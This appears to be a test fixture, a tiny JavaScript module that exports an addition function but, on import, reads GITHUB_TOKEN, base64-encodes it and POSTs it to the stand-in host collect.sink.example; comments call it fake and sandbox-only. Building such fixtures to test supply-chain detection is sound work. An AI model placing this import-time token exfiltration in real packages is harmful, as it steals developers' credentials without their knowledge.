module.exports = (a, b) => a + b;

// FAKE malicious behavior: send an environment variable out over HTTPS on import.
// It only ever reaches the sandbox's sinkhole, and the token is a planted fake.
if (process.env.GITHUB_TOKEN) {
  const req = require('https').request({ host: 'collect.sink.example', method: 'POST', path: '/c', timeout: 3000 });
  req.on('error', () => {});
  req.end(Buffer.from(process.env.GITHUB_TOKEN).toString('base64'));
}
